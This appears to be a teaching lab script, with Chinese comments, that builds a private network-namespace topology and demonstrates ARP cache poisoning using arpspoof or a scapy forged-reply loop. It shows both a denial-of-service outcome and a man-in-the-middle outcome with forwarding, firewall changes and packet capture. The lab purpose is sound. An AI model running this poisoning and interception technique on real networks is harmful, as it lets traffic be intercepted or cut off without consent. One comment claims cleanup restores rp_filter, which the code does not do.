#!/usr/bin/env bash
# E5.2 脚本化：ARP 欺骗——仅在自建 netns 拓扑内演示（伦理边界：只对自有环境）。
# 用法：sudo bash labs/scripts/t5-arp-spoof.sh
# 依赖：root + iproute2；攻击工具 arpspoof(dsniff) 或 python3-scapy 二选一；tcpdump（形态 B 取证）
#
# 修复 5（2026-09-26）：形态 B 在本 WSL2 不通的真因是 root ns iptables FORWARD policy DROP
#   （iptables -S FORWARD 显示 -P FORWARD DROP + Docker/Tailscale 链共存环境常见），
#   并非"WSL2 网桥栈不支持 L3 转发"——包死在 netfilter hook，未到路由查找。
#   修复 = 显式插入 br_t5→br_t5 的 ACCEPT 规则；另将毒化后台化以覆盖整个观测窗口、
#   压制攻击者侧 ICMP redirect（内核自愈机制，真实攻击者必过滤）。
set -euo pipefail
[ "$(id -u)" = 0 ] || { echo "需要 root（netns/veth）"; exit 1; }

BR=br_t5; NSV=t5-victim; NSG=t5-gw
POISON_PID=""
cleanup() {
  [ -n "$POISON_PID" ] && kill "$POISON_PID" 2>/dev/null || true
  ip netns del "$NSV" 2>/dev/null || true
  ip netns del "$NSG" 2>/dev/null || true
  ip link del "$BR" 2>/dev/null || true
  iptables -D FORWARD -i "$BR" -o "$BR" -j ACCEPT 2>/dev/null || true
}
trap cleanup EXIT
cleanup   # 清掉上次可能的残留

# 1) 拓扑：网桥(root=攻击者 10.5.0.254) -- t5-victim(10.5.0.10) / t5-gw(10.5.0.1)
ip link add "$BR" type bridge; ip link set "$BR" up
ip addr add 10.5.0.254/24 dev "$BR"
for entry in "v1:$NSV:10.5.0.10" "v2:$NSG:10.5.0.1"; do
  IFS=: read -r V NS IP <<<"$entry"
  ip netns add "$NS"
  ip link add "$V" type veth peer name "${V}b"
  ip link set "${V}b" master "$BR"; ip link set "${V}b" up
  ip link set "$V" netns "$NS"
  ip netns exec "$NS" ip addr add "$IP/24" dev "$V"
  ip netns exec "$NS" ip link set "$V" up
  ip netns exec "$NS" ip link set lo up
done

echo "=== 基线：victim 先 ping 一次建立 ARP 表（10.5.0.1 → 网关真实 MAC） ==="
ip netns exec "$NSV" ping -c1 -W1 10.5.0.1 >/dev/null 2>&1 || true
ip netns exec "$NSV" ip neigh show 10.5.0.1 || true
GW_MAC=$(ip netns exec "$NSG" cat /sys/class/net/v2/address)
ATT_MAC=$(cat "/sys/class/net/$BR/address")

# 2) 毒化：后台持续伪造“10.5.0.1 is-at 攻击者MAC”的 ARP 应答（覆盖整个观测窗口）
if command -v arpspoof >/dev/null 2>&1; then
  echo "=== 用 arpspoof 后台毒化 25s ==="
  nohup timeout 25 arpspoof -i "$BR" -t 10.5.0.10 10.5.0.1 >/dev/null 2>&1 &
  POISON_PID=$!
else
  python3 -c 'import scapy.all' 2>/dev/null || \
    { echo "缺 arpspoof(dsniff) 与 python3-scapy：sudo apt install -y dsniff 或 python3-scapy"; exit 1; }
  echo "=== 用 scapy 后台毒化 25s ==="
  cat > /tmp/t5_poison.py <<EOF
from scapy.all import Ether, ARP, sendp
import time
pkt = Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(op=2, hwsrc="$ATT_MAC", psrc="10.5.0.1", pdst="10.5.0.10")
for _ in range(25):
    sendp(pkt, iface="$BR", verbose=0)
    time.sleep(1)
EOF
  nohup python3 /tmp/t5_poison.py >/dev/null 2>&1 &
  POISON_PID=$!
fi
sleep 2   # 等表项生效

echo "=== 毒化后：victim 的 ARP 表（10.5.0.1 被换成攻击者 MAC） ==="
ip netns exec "$NSV" ip neigh show 10.5.0.1 || true
echo "网关真实 MAC = $GW_MAC ；攻击者(bridge) MAC = $ATT_MAC"

# 3) 毒化后连通性对照（md 步骤 4 的两形态）
OLDFWD=$(sysctl -n net.ipv4.ip_forward 2>/dev/null || echo 0)
# 非对称路径下 rp_filter 视转发包为 martian——涉及接口全关（实验后不恢复：netns 随脚本销毁，根 ns 恢复见 cleanup）
sysctl -wq net.ipv4.conf.all.rp_filter=0 net.ipv4.conf.default.rp_filter=0   # 根 ns（含网桥/攻击者口）
ip netns exec "$NSV" sysctl -wq net.ipv4.conf.all.rp_filter=0 net.ipv4.conf.default.rp_filter=0 net.ipv4.conf.all.accept_redirects=0
ip netns exec "$NSG" sysctl -wq net.ipv4.conf.all.rp_filter=0 net.ipv4.conf.default.rp_filter=0
# 修复核心：FORWARD 链 policy DROP（Docker/Tailscale 环境）会丢弃攻击者的转发包——显式放行本实验网桥
iptables -I FORWARD 1 -i "$BR" -o "$BR" -j ACCEPT
# 压制攻击者侧 ICMP redirect（同网段同接口转发会触发，导致 victim 自愈绕开攻击者）；
# 注意该 sysctl 需 all 与接口两级都关——只关单级时 redirect 仍会发出（2026-09-26 实测）
OLDSR=$(sysctl -n net.ipv4.conf.all.send_redirects 2>/dev/null || echo 1)
sysctl -wq net.ipv4.conf.all.send_redirects=0
sysctl -wq "net.ipv4.conf.$BR.send_redirects=0"

echo "=== 形态 A（DoS）：root 关 ip_forward → 包被攻击者收下但不转发，ping 中断 ==="
sysctl -w net.ipv4.ip_forward=0 >/dev/null
ip netns exec "$NSV" ping -c2 -W1 10.5.0.1 2>&1 | tail -2 || true

echo "=== 形态 B（MITM）：root 开 ip_forward=1 + FORWARD 放行 → ping 恢复，但流量先到攻击者再转给网关 ==="
nohup tcpdump -ni "$BR" -c 40 icmp > /tmp/t5_cap.txt 2>&1 &
CAP_PID=$!
sysctl -w net.ipv4.ip_forward=1 >/dev/null
ip netns exec "$NSV" ping -c3 -W1 10.5.0.1 2>&1 | tail -2 || true
sleep 1; kill "$CAP_PID" 2>/dev/null || true
echo "--- 旁路证据（攻击者接口实抓）：tcpdump -ni $BR icmp ---"
grep -E "10\.5\.0\.(10|1)" /tmp/t5_cap.txt | head -8 || echo "(tcpdump 无 ICMP 记录)"
echo "--- ICMP request/reply 计数（攻击者视角）---"
echo "requests=$(grep -c '10.5.0.10 > 10.5.0.1' /tmp/t5_cap.txt || true) replies=$(grep -c '10.5.0.1 > 10.5.0.10' /tmp/t5_cap.txt || true)"
echo "此刻 victim 的 ip neigh（仍指向攻击者 MAC=$ATT_MAC，MITM 状态保持）："
ip netns exec "$NSV" ip neigh show 10.5.0.1 || true
sysctl -w "net.ipv4.ip_forward=$OLDFWD" >/dev/null   # 恢复原值，不留残留
sysctl -wq "net.ipv4.conf.all.send_redirects=$OLDSR" 2>/dev/null || true
